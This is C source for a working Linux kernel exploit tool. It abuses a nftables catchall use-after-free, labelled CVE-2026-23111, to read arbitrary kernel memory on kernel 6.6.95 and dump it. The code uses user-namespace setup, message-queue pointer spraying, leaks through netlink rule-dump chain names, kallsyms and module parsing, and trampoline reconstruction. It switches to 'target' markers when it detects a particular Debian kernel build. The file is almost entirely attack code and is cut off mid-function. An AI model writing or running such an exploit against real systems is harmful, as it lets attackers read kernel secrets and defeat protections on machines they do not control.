/*
 * Fast multi-stream nftables arbitrary-read dumper for kernel 6.6.95
 * Based on poc/exploit_61.c (CVE-2026-23111 catchall UAF).
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <endian.h>
#include <err.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <linux/netfilter.h>
#include <linux/netfilter/nf_tables.h>
#include <linux/netfilter/nfnetlink.h>
#include <linux/netlink.h>
#include <net/if.h>
#include <netinet/in.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/wait.h>
#include <time.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "markers.h"
#include "markers_target.h"

static const struct marker_ent *g_markers = g_markers_local;
static int g_nmarkers = N_MARKERS_LOCAL;

#ifndef NFT_MSG_GETRULE
#define NFT_MSG_GETRULE 7
#endif

#define NFT_CHAIN_NAME 88
#define MSG_TEXT_SZ 80
#define MSG_PTR_OFF 40
#define MAX_SPRAY 190

struct nlbuf { char *data; int len; int cap; };
static void nlbuf_init(struct nlbuf *b, int cap) {
    b->data = calloc(1, cap); b->cap = cap; b->len = 0;
    if (!b->data) err(1, "calloc");
}
static void nb_need(struct nlbuf *b, int n) {
    if (b->len + n + 256 > b->cap) {
        int nc = b->cap * 2; while (b->len + n + 256 > nc) nc *= 2;
        b->data = realloc(b->data, nc);
        if (!b->data) err(1, "realloc");
        memset(b->data + b->cap, 0, nc - b->cap); b->cap = nc;
    }
}
static void batch_begin(struct nlbuf *b, uint32_t *seq) {
    nb_need(b, 64);
    struct nlmsghdr *nlh = (void*)(b->data + b->len);
    struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = NFNL_MSG_BATCH_BEGIN; nlh->nlmsg_flags = NLM_F_REQUEST;
    nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = AF_UNSPEC;
    nfg->version = NFNETLINK_V0; nfg->res_id = NFNL_SUBSYS_NFTABLES;
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static void batch_end(struct nlbuf *b, uint32_t *seq) {
    nb_need(b, 64);
    struct nlmsghdr *nlh = (void*)(b->data + b->len);
    struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = NFNL_MSG_BATCH_END; nlh->nlmsg_flags = NLM_F_REQUEST;
    nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = AF_UNSPEC;
    nfg->version = NFNETLINK_V0; nfg->res_id = NFNL_SUBSYS_NFTABLES;
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static struct nlmsghdr *nft_begin(struct nlbuf *b, uint16_t t, uint16_t f,
                                   uint8_t fam, uint32_t *seq) {
    nb_need(b, 256);
    struct nlmsghdr *nlh = (void*)(b->data + b->len); struct nfgenmsg *nfg;
    nlh->nlmsg_len = NLMSG_LENGTH(sizeof(*nfg));
    nlh->nlmsg_type = (NFNL_SUBSYS_NFTABLES << 8) | t;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK | f; nlh->nlmsg_seq = (*seq)++;
    nfg = NLMSG_DATA(nlh); nfg->nfgen_family = fam;
    nfg->version = NFNETLINK_V0; nfg->res_id = 0;
    return nlh;
}
static void nft_end(struct nlbuf *b, struct nlmsghdr *nlh) {
    b->len += NLMSG_ALIGN(nlh->nlmsg_len);
}
static void nla_add(struct nlmsghdr *nlh, uint16_t type, const void *data, uint16_t len) {
    struct nlattr *nla = (void*)((char*)nlh + NLMSG_ALIGN(nlh->nlmsg_len));
    nla->nla_type = type; nla->nla_len = NLA_HDRLEN + len;
    if (data && len) memcpy((char*)nla + NLA_HDRLEN, data, len);
    nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + NLA_ALIGN(nla->nla_len);
}
static void nla_add_str(struct nlmsghdr *nlh, uint16_t t, const char *s) {
    nla_add(nlh, t, s, strlen(s) + 1);
}
static void nla_add_u32(struct nlmsghdr *nlh, uint16_t t, uint32_t v) {
    v = htonl(v); nla_add(nlh, t, &v, 4);
}
static int nla_nest_start(struct nlmsghdr *nlh, uint16_t type) {
    int off = NLMSG_ALIGN(nlh->nlmsg_len);
    struct nlattr *nla = (void*)((char*)nlh + off);
    nla->nla_type = type | NLA_F_NESTED; nla->nla_len = NLA_HDRLEN;
    nlh->nlmsg_len = off + NLA_HDRLEN; return off;
}
static void nla_nest_end(struct nlmsghdr *nlh, int off) {
    struct nlattr *nla = (void*)((char*)nlh + off);
    nla->nla_len = NLMSG_ALIGN(nlh->nlmsg_len) - off;
}
static void write_file(const char *path, const char *data) {
    int fd = open(path, O_WRONLY);
    if (fd >= 0) { (void)write(fd, data, strlen(data)); close(fd); }
}
static void setup_ns(void) {
    uid_t uid = getuid(); gid_t gid = getgid();
    char buf[256];
    if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0) err(1, "unshare");
    write_file("/proc/self/setgroups", "deny");
    snprintf(buf, sizeof(buf), "0 %d 1", uid); write_file("/proc/self/uid_map", buf);
    snprintf(buf, sizeof(buf), "0 %d 1", gid); write_file("/proc/self/gid_map", buf);
}
static void nl_send(int fd, struct nlbuf *b) {
    struct sockaddr_nl sa = { .nl_family = AF_NETLINK };
    if (sendto(fd, b->data, b->len, 0, (struct sockaddr*)&sa, sizeof(sa)) < 0)
        err(1, "sendto");
}
static int nl_drain(int fd) {
    char rbuf[65536]; ssize_t n; int last_err = 0;
    for (;;) {
        n = recv(fd, rbuf, sizeof(rbuf), MSG_DONTWAIT);
        if (n <= 0) break;
        struct nlmsghdr *h = (struct nlmsghdr*)rbuf;
        int rem = n;
        while (NLMSG_OK(h, (unsigned int)rem)) {
            if (h->nlmsg_type == NLMSG_ERROR) {
                struct nlmsgerr *e = NLMSG_DATA(h);
                if (e->error != 0) last_err = e->error;
            }
            h = NLMSG_NEXT(h, rem);
        }
    }
    return last_err;
}

static struct nlattr *find_attr(void *base, int len, uint16_t t) {
    struct nlattr *a = base;
    while (len >= (int)NLA_HDRLEN) {
        int alen = a->nla_len;
        if (alen < (int)NLA_HDRLEN || alen > len) break;
        if ((a->nla_type & NLA_TYPE_MASK) == t) return a;
        int step = NLA_ALIGN(alen);
        len -= step; a = (void*)((char*)a + step);
    }
    return NULL;
}
#define ATTR_DATA(a) ((void*)((char*)(a) + NLA_HDRLEN))
#define ATTR_PLEN(a) ((int)((a)->nla_len - NLA_HDRLEN))

static const char *TABLE = "lk_table";
static const char *BCHAIN = "base_chain";
static uint8_t g_family = NFPROTO_IPV4;

typedef void (*rule_cb_t)(uint64_t handle, const uint8_t *name, int nlen, void *arg);
static int getrule_dump(int nf, uint32_t *seq, rule_cb_t cb, void *arg) {
    struct nlbuf b; nlbuf_init(&b, 4096);
    struct nlmsghdr *nlh = nft_begin(&b, NFT_MSG_GETRULE, NLM_F_DUMP, g_family, seq);
    nla_add_str(nlh, NFTA_RULE_TABLE, TABLE);
    nla_add_str(nlh, NFTA_RULE_CHAIN, BCHAIN);
    nft_end(&b, nlh);
    nl_send(nf, &b);
    free(b.data);

    char *rbuf = malloc(1 << 20);
    if (!rbuf) err(1, "malloc rbuf");
    int nrule = 0, err = 0, done = 0;
    for (;;) {
        ssize_t n = recv(nf, rbuf, 1 << 20, 0);
        if (n <= 0) { err = n ? -errno : -EIO; break; }
        struct nlmsghdr *h = (struct nlmsghdr*)rbuf;
        int rem = n;
        while (NLMSG_OK(h, (unsigned int)rem)) {
            if (h->nlmsg_type == NLMSG_DONE) { done = 1; break; }
            if (h->nlmsg_type == NLMSG_ERROR) {
                struct nlmsgerr *e = NLMSG_DATA(h);
                if (e->error) err = e->error;
                done = 1; break;
            }
            void *attrs = (char*)NLMSG_DATA(h) + sizeof(struct nfgenmsg);
            int alen = h->nlmsg_len - NLMSG_LENGTH(sizeof(struct nfgenmsg));
            struct nlattr *ha = find_attr(attrs, alen, NFTA_RULE_HANDLE);
            uint64_t handle = 0;
            if (ha && ATTR_PLEN(ha) >= 8) {
                uint64_t be; memcpy(&be, ATTR_DATA(ha), 8);
                handle = be64toh(be);
            }
            struct nlattr *exprs = find_attr(attrs, alen, NFTA_RULE_EXPRESSIONS);
            if (exprs) {
                struct nlattr *el = find_attr(ATTR_DATA(exprs), ATTR_PLEN(exprs), NFTA_LIST_ELEM);
                if (el) {
                    struct nlattr *ed = find_attr(ATTR_DATA(el), ATTR_PLEN(el), NFTA_EXPR_DATA);
                    if (ed) {
                        struct nlattr *idata = find_attr(ATTR_DATA(ed), ATTR_PLEN(ed), 2);
                        if (idata) {
                            struct nlattr *verd = find_attr(ATTR_DATA(idata), ATTR_PLEN(idata), 2);
                            if (verd) {
                                struct nlattr *cn = find_attr(ATTR_DATA(verd), ATTR_PLEN(verd), 2);
                                if (cn) cb(handle, ATTR_DATA(cn), ATTR_PLEN(cn), arg);
                            }
                        }
                    }
                }
            }
            nrule++;
            h = NLMSG_NEXT(h, rem);
        }
        if (done) break;
    }
    free(rbuf);
    if (err) fprintf(stderr, "[!] getrule_dump err=%d\n", err);
    return err ? err : nrule;
}

static int g_ns;
static char **g_tnames;
static uint64_t *g_handles;
static int stream_of_handle(uint64_t h) {
    for (int i = 0; i < g_ns; i++) if (g_handles[i] == h) return i;
    return -1;
}
static void pre_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    (void)arg;
    for (int i = 0; i < g_ns; i++) {
        int l = strlen(g_tnames[i]) + 1;
        if (nlen == l && memcmp(name, g_tnames[i], l) == 0) {
            g_handles[i] = handle;
            return;
        }
    }
}

static uint64_t now_ms(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}
static uint64_t now_us(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}

struct msgbuf80 { long mtype; unsigned char mtext[MSG_TEXT_SZ]; };
static void msg_make_ptr(struct msgbuf80 *m, long mtype, uint64_t ptr) {
    memset(m, 0, sizeof(*m));
    m->mtype = mtype;
    memcpy(m->mtext + MSG_PTR_OFF, &ptr, 8);
}
static void msg_update(int qid, long mtype, uint64_t ptr) {
    struct msgbuf80 r, m;
    ssize_t n = msgrcv(qid, &r, MSG_TEXT_SZ, mtype, 0);
    if (n < 0) err(1, "msgrcv mtype=%ld", mtype);
    msg_make_ptr(&m, mtype, ptr);
    if (msgsnd(qid, &m, MSG_TEXT_SZ, 0) < 0) err(1, "msgsnd mtype=%ld", mtype);
}

struct map_ctx { int *smid; int sprayed; };
static void map_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct map_ctx *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || c->smid[s]) return;
    for (int j = 0; j < c->sprayed; j++) {
        int l = strlen(g_markers[j].s) + 1;
        if (nlen == l && memcmp(name, g_markers[j].s, l) == 0) {
            c->smid[s] = j + 1;
            return;
        }
    }
}

struct verify_ctx { uint64_t handle; const char *s; int l; int ok; };
static void verify_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct verify_ctx *c = arg;
    if (handle == c->handle && nlen == c->l && memcmp(name, c->s, c->l) == 0)
        c->ok = 1;
}

struct round_ctx {
    uint8_t *out;
    uint64_t dump_base;
    uint64_t *target;
    uint64_t *seg_end;
    int *active;
    int *seen;
    int *badlen;
    int K;
    uint64_t total_read;
    int maxlen;
};
static void round_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct round_ctx *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || !c->active[s] || c->seen[s]) return;
    c->seen[s] = 1;
    if (nlen <= 0) { c->badlen[s]++; return; }
    uint64_t t = c->target[s];
    if (t < c->dump_base) return;
    uint64_t off = t - c->dump_base;
    uint64_t avail = c->seg_end[s] > t ? c->seg_end[s] - t : 0;
    uint64_t cp = (uint64_t)nlen < avail ? (uint64_t)nlen : avail;
    if (off + cp <= (uint64_t)(c->seg_end[s] - c->dump_base) && off < (1ULL<<40)) {
        memcpy(c->out + off, name, cp);
    }
    c->target[s] = t + (uint64_t)nlen;
    c->total_read += (uint64_t)nlen;
    if (nlen > c->maxlen) c->maxlen = nlen;
}

static uint64_t fnv1a(const uint8_t *p, size_t n) {
    uint64_t h = 1469598103934665603ULL;
    for (size_t i = 0; i < n; i++) { h ^= p[i]; h *= 1099511628211ULL; }
    return h;
}

/* ===================== kdump extensions ===================== */
struct sym { uint64_t addr; char type; char name[512]; char mod[128]; };
static struct sym *g_sym;
static int g_nsym;
static struct sym **g_byname;

static int cmp_sym_addr(const void *a, const void *b) {
    const struct sym *x = a, *y = b;
    if (x->addr < y->addr) return -1;
    if (x->addr > y->addr) return 1;
    return strcmp(x->name, y->name);
}
static int cmp_byname(const void *a, const void *b) {
    const struct sym *x = *(const struct sym * const *)a;
    const struct sym *y = *(const struct sym * const *)b;
    int r = strcmp(x->name, y->name);
    if (r) return r;
    /* prefer kernel (non-module) symbol */
    if (!x->mod[0] && y->mod[0]) return -1;
    if (x->mod[0] && !y->mod[0]) return 1;
    return strcmp(x->mod, y->mod);
}
static int load_kallsyms(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) { perror("kallsyms"); return -1; }
    char line[2048];
    int cap = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned long long a; char t; char nm[512]; char extra[256];
        extra[0] = 0;
        int n = sscanf(line, "%llx %c %511s %255s", &a, &t, nm, extra);
        if (n < 3) continue;
        if (n >= 4 && extra[0] == '[') {
            size_t l = strlen(extra);
            if (l && extra[l-1] == ']') extra[l-1] = 0;
            memmove(extra, extra + 1, strlen(extra) + 1);
        } else extra[0] = 0;
        if (g_nsym == cap) {
            cap = cap ? cap * 2 : 8192;
            g_sym = realloc(g_sym, (size_t)cap * sizeof(*g_sym));
            if (!g_sym) err(1, "realloc syms");
        }
        struct sym *s = &g_sym[g_nsym++];
        s->addr = a; s->type = t;
        snprintf(s->name, sizeof(s->name), "%s", nm);
        snprintf(s->mod, sizeof(s->mod), "%s", extra);
    }
    fclose(f);
    if (!g_nsym) return -1;
    qsort(g_sym, g_nsym, sizeof(*g_sym), cmp_sym_addr);
    g_byname = calloc(g_nsym, sizeof(*g_byname));
    if (!g_byname) err(1, "calloc byname");
    for (int i = 0; i < g_nsym; i++) g_byname[i] = &g_sym[i];
    qsort(g_byname, g_nsym, sizeof(*g_byname), cmp_byname);
    return 0;
}
static struct sym *lookup_sym(const char *name) {
    int lo = 0, hi = g_nsym - 1;
    while (lo <= hi) {
        int mid = (lo + hi) / 2;
        int r = strcmp(g_byname[mid]->name, name);
        if (r == 0) {
            /* prefer kernel symbol; scan adjacent equal names */
            for (int i = mid; i >= 0 && strcmp(g_byname[i]->name, name) == 0; i--)
                if (!g_byname[i]->mod[0]) return g_byname[i];
            for (int i = mid + 1; i < g_nsym && strcmp(g_byname[i]->name, name) == 0; i++)
                if (!g_byname[i]->mod[0]) return g_byname[i];
            return g_byname[mid];
        }
        if (r < 0) lo = mid + 1; else hi = mid - 1;
    }
    return NULL;
}
static uint64_t symval(const char *name) {
    struct sym *s = lookup_sym(name);
    return s ? s->addr : 0;
}
static uint64_t next_symbol_addr(uint64_t a) {
    int lo = 0, hi = g_nsym;
    while (lo < hi) {
        int mid = (lo + hi) / 2;
        if (g_sym[mid].addr <= a) lo = mid + 1; else hi = mid;
    }
    return lo < g_nsym ? g_sym[lo].addr : 0;
}

enum { SEG_READ = 0, SEG_FILL = 1, SEG_SCT = 2, SEG_APIC = 3, SEG_PTR16 = 4 };
struct seg {
    char name[128];
    uint64_t addr, len;
    int kind;
    uint8_t fill;
    uint8_t *buf;
    uint64_t missing;
    uint64_t first_stall;
};
static struct seg *g_seg;
static int g_nseg, g_capseg;

static struct seg *add_seg(const char *name, uint64_t addr, uint64_t len, int kind, uint8_t fill) {
    if (!len) return NULL;
    if (g_nseg == g_capseg) {
        g_capseg = g_capseg ? g_capseg * 2 : 32;
        g_seg = realloc(g_seg, (size_t)g_capseg * sizeof(*g_seg));
        if (!g_seg) err(1, "realloc segs");
    }
    struct seg *s = &g_seg[g_nseg++];
    memset(s, 0, sizeof(*s));
    snprintf(s->name, sizeof(s->name), "%s", name);
    s->addr = addr; s->len = len; s->kind = kind; s->fill = fill;
    return s;
}

static int g_nf, g_qid, g_K, g_nworking;
static uint32_t g_seq;
static int *g_working, *g_stream_mid;
static uint64_t g_safe_marker;
static int g_outfile_fd = -1;
static int g_manifest_fd = -1;
static char **g_out_names;
static int *g_out_fds;
static int g_nout;

#define MAX_MODS 64
struct mod_pre {
    char name[64];
    uint64_t total_size;
    uint64_t text_base;
    uint64_t this_mod;
    uint64_t coresize;
    uint64_t initsize;
};
static struct mod_pre g_mods[MAX_MODS];
static int g_nmods;
static void add_out_candidate(const char *dir, const char *name);

static int read_text_file(const char *path, char *buf, size_t cap) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    if (!fgets(buf, (int)cap, f)) { fclose(f); buf[0] = 0; return -1; }
    fclose(f);
    size_t l = strlen(buf);
    while (l && (buf[l - 1] == '\n' || buf[l - 1] == '\r')) buf[--l] = 0;
    return 0;
}

static void select_markers(void) {
    const char *m = getenv("MARKERS");
    int use_target = -1;
    if (m && *m) {
        if (!strcmp(m, "target") || !strcmp(m, "target-bck")) use_target = 1;
        else if (!strcmp(m, "local")) use_target = 0;
    }
    if (use_target < 0) {
        char ver[512] = {0};
        if (read_text_file("/proc/version", ver, sizeof(ver)) == 0) {
            /* Target: 6.6.95.bck.4-rc6-amd64 #rc6 SMP Debian; local test build: 6.6.95.bck */
            if (strstr(ver, "bck.4") || strstr(ver, "-amd64") || strstr(ver, "Debian"))
                use_target = 1;
        }
    }
    if (use_target < 0) use_target = 0;
    if (use_target) {
        g_markers = g_markers_target;
        g_nmarkers = (int)N_MARKERS_TARGET;
        printf("[*] markers: target (%d entries)\n", g_nmarkers);
    } else {
        g_markers = g_markers_local;
        g_nmarkers = (int)N_MARKERS_LOCAL;
        printf("[*] markers: local (%d entries)\n", g_nmarkers);
    }
}

static void pre_discover_modules(void) {
    g_nmods = 0;
    int use_sysfs = 1;
    const char *ms = getenv("MOD_SYSFS");
    if (ms && atoi(ms) == 0) use_sysfs = 0;
    FILE *f = fopen("/proc/modules", "r");
    if (!f) {
        fprintf(stderr, "[!] modules: cannot open /proc/modules: %s\n", strerror(errno));
        return;
    }
    char line[1024];
    while (g_nmods < MAX_MODS && fgets(line, sizeof(line), f)) {
        char name[64], deps[256], state[32];
        unsigned long long sz = 0, addr = 0;
        int refs = 0;
        if (sscanf(line, "%63s %llu %d %255s %31s %llx", name, &sz, &refs,
                   deps, state, &addr) != 6)
            continue;
        struct mod_pre *m = &g_mods[g_nmods];
        memset(m, 0, sizeof(*m));
        snprintf(m->name, sizeof(m->name), "%s", name);
        m->total_size = sz;
        m->text_base = addr;
        char path[512], buf[256];
        if (use_sysfs) {
            snprintf(path, sizeof(path), "/sys/module/%s/sections/.gnu.linkonce.this_module", name);
            if (read_text_file(path, buf, sizeof(buf)) == 0) {
                m->this_mod = strtoull(buf, NULL, 0);
            } else {
                fprintf(stderr, "[!] modules: cannot read %s: %s\n", path, strerror(errno));
            }
            snprintf(path, sizeof(path), "/sys/module/%s/coresize", name);
            if (read_text_file(path, buf, sizeof(buf)) == 0)
                m->coresize = strtoull(buf, NULL, 0);
            snprintf(path, sizeof(path), "/sys/module/%s/initsize", name);
            if (read_text_file(path, buf, sizeof(buf)) == 0)
                m->initsize = strtoull(buf, NULL, 0);
        }
        printf("[*] module %-24s size=%llu base=%016llx this=%016llx coresize=%llu\n",
               m->name, sz, addr, (unsigned long long)m->this_mod,
               (unsigned long long)m->coresize);
        g_nmods++;
    }
    fclose(f);
    if (!use_sysfs)
        printf("[*] modules: sysfs discovery disabled (MOD_SYSFS=0); will resolve via kread\n");
    printf("[*] modules discovered: %d\n", g_nmods);
}

static const char *g_mod_mem_names[4] = { "text", "data", "rodata", "ro_after_init" };

static void add_module_output_candidates(const char *dir) {
    for (int i = 0; i < g_nmods; i++) {
        for (int t = 0; t < 4; t++) {
            char nm[128];
            snprintf(nm, sizeof(nm), "mod_%s_%s", g_mods[i].name, g_mod_mem_names[t]);
            add_out_candidate(dir, nm);
        }
    }
}

static void stream_update(int s, uint64_t ptr) {

    if (getenv("ALLUPD")) {
        struct msgbuf80 r, mm;
        for (int t = 1; t <= MAX_SPRAY; t++) {
            if (msgrcv(g_qid, &r, MSG_TEXT_SZ, t, IPC_NOWAIT) < 0) continue;
            msg_make_ptr(&mm, (long)t, ptr);
            msgsnd(g_qid, &mm, MSG_TEXT_SZ, 0);
        }
        return;
    }    msg_update(g_qid, g_stream_mid[s], ptr);
}

struct item_rd {
    uint64_t *addrs;
    int item_len;
    uint8_t *out;
    int n;
    int *got;
    int *stream_item;
    int *seen;
    int *active;
    int K;
};
static void item_rd_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct item_rd *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || s >= c->K || c->stream_item[s] < 0 || !c->active[s] || c->seen[s]) return;
    c->seen[s] = 1;
    if (nlen <= 0) return;
    int i = c->stream_item[s];
    int rem = c->item_len - c->got[i];
    if (rem <= 0) return;
    int cp = nlen < rem ? nlen : rem;
    memcpy(c->out + (size_t)i * c->item_len + c->got[i], name, cp);
    c->got[i] += cp;
}
static int read_items(uint64_t *addrs, int item_len, uint8_t *out, int n) {
    if (n <= 0) return 0;
    int *got = calloc(n, sizeof(int));
    int *stream_item = malloc(sizeof(int) * g_K);
    int *seen = calloc(g_K, sizeof(int));
    int *active = calloc(g_K, sizeof(int));
    if (!got || !stream_item || !seen || !active) err(1, "calloc items");
    for (int s = 0; s < g_K; s++) stream_item[s] = -1;
    struct item_rd c = { .addrs = addrs, .item_len = item_len, .out = out, .n = n,
                         .got = got, .stream_item = stream_item, .seen = seen,
                         .active = active, .K = g_K };
    int next = 0, failed = 0;
    for (;;) {
        int any = 0;
        for (int s = 0; s < g_K; s++) {
            active[s] = 0;
            if (!g_working[s]) continue;
            if (stream_item[s] >= 0 && got[stream_item[s]] >= item_len)
                stream_item[s] = -1;
            if (stream_item[s] < 0) {
                if (next < n) { stream_item[s] = next++; got[stream_item[s]] = 0; }
                else stream_item[s] = -2;
            }
            if (stream_item[s] >= 0) {
                int i = stream_item[s];
                stream_update(s, addrs[i] + (uint64_t)got[i]);
                active[s] = 1; seen[s] = 0; any = 1;
            }
        }
        if (!any) break;
        int rc = getrule_dump(g_nf, &g_seq, item_rd_cb, &c);
        if (rc < 0) { failed += n; break; }
        int missing = 0;
        for (int s = 0; s < g_K; s++) if (active[s] && !seen[s]) missing++;
        for (int tr = 0; tr < 4 && missing; tr++) {
            for (int s = 0; s < g_K; s++) if (active[s]) seen[s] = 0;
            rc = getrule_dump(g_nf, &g_seq, item_rd_cb, &c);
            if (rc < 0) break;
            missing = 0;
            for (int s = 0; s < g_K; s++) if (active[s] && !seen[s]) missing++;
        }
        if (missing) {
            for (int s = 0; s < g_K; s++) {
                if (active[s] && !seen[s]) {
                    int i = stream_item[s];
                    if (i >= 0) { got[i] = item_len; failed++; }
                }
            }
        }
    }
    for (int s = 0; s < g_K; s++) if (g_working[s]) stream_update(s, g_safe_marker);
    free(got); free(stream_item); free(seen); free(active);
    return failed;
}

static int dump_seg_read(struct seg *sg);
static uint64_t sct_tramp_func(const char *sct_name, const char **kind) {
    const char *suffix = sct_name + 7; /* after __SCT__ */
    if (strncmp(suffix, "tp_func_", 8) == 0) {
        char fn[512];
        snprintf(fn, sizeof(fn), "__traceiter_%s", suffix + 8);
        *kind = "traceiter";
        return symval(fn);
    }
    if (strcmp(suffix, "bpf_dispatcher_xdp_call") == 0) {
        *kind = "bpf";
        return symval("bpf_dispatcher_nop_func");
    }
    *kind = "unknown";
    return 0;
}
static void sct_encode_tramp(uint8_t *p, uint64_t tramp, uint64_t func) {
    if (!func) {
        p[0] = 0xc3; p[1] = 0xcc; p[2] = 0x90; p[3] = 0x90; p[4] = 0x90;
        p[5] = 0x0f; p[6] = 0xb9; p[7] = 0xcc;
        return;
    }
    p[0] = 0xe9;
    int32_t rel = (int32_t)((int64_t)func - (int64_t)(tramp + 5));
    memcpy(p + 1, &rel, 4);
    p[5] = 0x0f; p[6] = 0xb9; p[7] = 0xcc;
}
static int dump_sct_seg(struct seg *sg) {
    if (dump_seg_read(sg) < 0) return -1;
    uint64_t gap = sg->first_stall ? sg->first_stall : sg->addr + sg->len;
    if (gap < sg->addr || gap > sg->addr + sg->len) gap = sg->addr + sg->len;
    int filled = 0, unresolved = 0, checked = 0, mismatch = 0;
    for (int i = 0; i < g_nsym; i++) {
        struct sym *s = &g_sym[i];
        if (s->mod[0]) continue;
        if (strncmp(s->name, "__SCT__", 7) != 0) continue;
        if (s->addr < sg->addr || s->addr + 8 > sg->addr + sg->len) continue;
        if (((s->addr - sg->addr) & 7) != 0) continue;
        const char *kind = NULL;
        uint64_t func = sct_tramp_func(s->name, &kind);
        uint8_t exp[8];
        if (func) sct_encode_tramp(exp, s->addr, func);
        if (s->addr + 8 <= gap) {
            if (func) {
                checked++;
                if (memcmp(sg->buf + (s->addr - sg->addr), exp, 8) != 0) {
                    mismatch++;
                    if (mismatch <= 8)
                        fprintf(stderr, "[!] sct verify mismatch %s (%s)\n", s->name, kind);
                }
            }
            continue;
        }
        if (!func) {
            unresolved++;
            if (unresolved <= 16)
                fprintf(stderr, "[!] sct unresolved %s\n", s->name);
            continue;
        }
        memcpy(sg->buf + (s->addr - sg->addr), exp, 8);
        filled++;
    }
    sg->missing = (uint64_t)unresolved * 8;
    printf("[+] sct %-16s gap=%016llx filled=%d unresolved=%d verified=%d mismatch=%d\n",
           sg->name, (unsigned long long)gap, filled, unresolved, checked, mismatch);
    return 0;
}

struct probe_apic_ctx {
    struct seg *sg;
    int *stream_item;
    int *seen;
    int *active;
    int *nlen;
    uint8_t *rbytes;
    int K;
};
static void probe_apic_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct probe_apic_ctx *c = arg;
    int s = stream_of_handle(handle);
    if (s < 0 || s >= c->K || c->stream_item[s] < 0 || !c->active[s] || c->seen[s]) return;
    c->seen[s] = 1;
    int i = c->stream_item[s];
    c->nlen[i] = nlen;
    if (nlen >= 1) c->rbytes[(size_t)i * 2] = name[0];
    if (nlen >= 2) c->rbytes[(size_t)i * 2 + 1] = name[1];
}
static int probe_apic(struct seg *sg, int count) {
    sg->buf = calloc(1, sg->len);
    if (!sg->buf) err(1, "calloc apic");
    memset(sg->buf, 0xff, sg->len);
    uint64_t n_entries = sg->len / 2;
    if ((uint64_t)count > n_entries) count = (int)n_entries;
    if (count < 1) return 0;
    int *stream_item = malloc(sizeof(int) * g_K);
    int *seen = calloc(g_K, sizeof(int));
    int *active = calloc(g_K, sizeof(int));
    int *nlen = calloc(count, sizeof(int));
    uint8_t *rbytes = calloc((size_t)count, 2);
    if (!stream_item || !seen || !active || !nlen || !rbytes) err(1, "alloc apic");
    for (int s = 0; s < g_K; s++) stream_item[s] = -1;
    struct probe_apic_ctx c = { .sg = sg, .stream_item = stream_item, .seen = seen,
                                .active = active, .nlen = nlen, .rbytes = rbytes, .K = g_K };
    int next = 0, changed = 0;
    for (;;) {
        int any = 0;
        for (int s = 0; s < g_K; s++) {
            active[s] = 0;
            if (!g_working[s]) continue;
            if (stream_item[s] < 0) {
                if (next < count) stream_item[s] = next++;
                else { stream_item[s] = -2; continue; }
            }
            int i = stream_item[s];
            stream_update(s, sg->addr + (uint64_t)i * 2);
            active[s] = 1; seen[s] = 0; any = 1;
        }
        if (!any) break;
        int rc = getrule_dump(g_nf, &g_seq, probe_apic_cb, &c);
        if (rc < 0) break;
        for (int s = 0; s < g_K; s++) {
            if (!active[s]) continue;
            int i = stream_item[s];
            if (seen[s]) {
                if (nlen[i] == 1) {
                    sg->buf[(size_t)i * 2] = 0;
                    sg->buf[(size_t)i * 2 + 1] = 0;
                    changed++;
                } else if (nlen[i] == 2) {
                    sg->buf[(size_t)i * 2] = rbytes[(size_t)i * 2];
                    sg->buf[(size_t)i * 2 + 1] = rbytes[(size_t)i * 2 + 1];
                    changed++;
                }
            }
            stream_item[s] = -1;
        }
    }
    for (int s = 0; s < g_K; s++) if (g_working[s]) stream_update(s, g_safe_marker);
    printf("[+] probe %-16s entries=%d changed=%d\n", sg->name, count, changed);
    free(stream_item); free(seen); free(active); free(nlen); free(rbytes);
    return 0;
}

static int dump_seg_read(struct seg *sg) {
    if (!sg->len) return 0;
    sg->buf = calloc(1, sg->len);
    if (!sg->buf) err(1, "calloc seg");
    uint64_t *target = calloc(g_K, sizeof(uint64_t));
    uint64_t *seg_end = calloc(g_K, sizeof(uint64_t));
    uint64_t *slice_start = calloc(g_K, sizeof(uint64_t));
    int *active = calloc(g_K, sizeof(int));
    int *seen = calloc(g_K, sizeof(int));
    int *badlen = calloc(g_K, sizeof(int));
    int *finished = calloc(g_K, sizeof(int));
    if (!target || !seg_end || !slice_start || !active || !seen || !badlen || !finished)
        err(1, "calloc seg state");
    int wj = 0;
    for (int s = 0; s < g_K; s++) {
        if (!g_working[s]) { finished[s] = 1; continue; }
        uint64_t st = sg->addr + (sg->len * (uint64_t)wj) / (uint64_t)g_nworking;
